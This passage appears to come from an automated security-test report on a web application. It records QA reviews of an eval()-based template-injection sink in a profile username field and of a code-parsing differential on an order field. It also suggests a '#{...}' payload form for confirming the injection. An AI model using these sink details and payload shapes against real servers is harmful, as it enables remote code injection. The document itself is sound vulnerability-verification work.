QA interpretation from review 1. Step 41 (observed). Known-identifier vs unknown-identifier differential (steps 33-40), repeated twice for two different known globals, consistently shows 500 for unknown names and 200 for known names, establishing that orderLinesData is actually parsed and executed as code by notevil in the vm (ruling out the counter-hypothesis that it is treated as an inert string), while no computed result is reflected and no escape or side effect was demonstrated.
QA interpretation from review 1. Step 31 (open). Earlier arithmetic-reflection experiment (steps 21-30) found no computed result returned in the response body, so code execution could not be confirmed via reflected output; this gap was properly addressed by the later name-error differential rather than left unresolved.
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-035"></a>
<details>
<summary>T-035: test plan, the test agent's explanation, evidence review</summary>

**Test agent's explanation** (not proof)

```text
Source confirms an eval()-based template injection sink at routes/userProfile.ts:65 when username matches /#{(.*)}/ and the usernameXssChallenge gate is enabled. However, the Verifier's control-character probe for this injection could not be executed within marker constraints: the required syntax #{...} conflicts with the VER-014 requirement that every write carry the literal marker, and the generated metacharacter controls (${, {{) could not be placed in a fixed field without breaking the required #{...} wrapper, so plan_test was refused twice. No successful request against the sink was made, so attacker control over the eval path could not be verified at runtime.
```

**Other observations** (not verified)

```text
routes/userProfile.ts:65 contains eval(code) on user-controlled username when gated by usernameXssChallenge and username matches /#{(.*)}/
routes/updateUserProfile.ts allows account-1 to set req.body.username directly, which becomes user.username read back at /profile
Plan_test twice refused by the Verifier's control-character probe due to marker/placeholder conflicts; no budget remained to retry
Derived request: GET /profile, resolved from the source before the test. Reason: server.ts:704 registers it for a handler of routes/userProfile.ts
Derived request: POST /profile, resolved from the source for the plan that names it. Reason: server.ts:705 declares it; derived by the Verifier for the plan that names it (VER-008)
```

#### Technical QA

needs-attention. 1 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
Technical objections remain; correction rounds or test steps are exhausted.
QA interpretation from review 1. Step 1 (observed). Source confirms eval(code) sink at routes/userProfile.ts:65 reached when username matches /#{(.*)}/ and usernameXssChallenge is enabled.
QA interpretation from review 1. Step 9 (observed). updateUserProfile.ts shows POST /profile sets user.username directly from req.body.username with no visible sanitization, supporting attacker control reaching the sink.
QA interpretation from review 1. Step 10 (open). plan_test with nested {{expression}} inside #{...} was refused by marker-placement rules; an alternative template embedding the marker as a literal string rather than a brace placeholder was not attempted before exhausting retries.

The agent only tried expression_template forms nesting a second brace construct ({{expression}}) inside the required #{...} wrapper, refused twice for breaking marker placement. It did not try a template keeping the marker as a plain quoted string literal inside the eval'd code, e.g. "#{'vrf7dd80875'}" (code becomes the quoted marker, eval returns the marker itself, reflected into pug output). That form keeps the marker literal and intact without an unbalanced {{ }} placeholder, and may satisfy marker rules while exercising the eval sink against the live route.
Follow-up question: Can a confirming test use expression_template '#{<marker-as-quoted-string-literal>}' (no nested double-brace placeholder) to check whether the Verifier accepts marker placement and whether eval's result is reflected in the /profile response?
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>
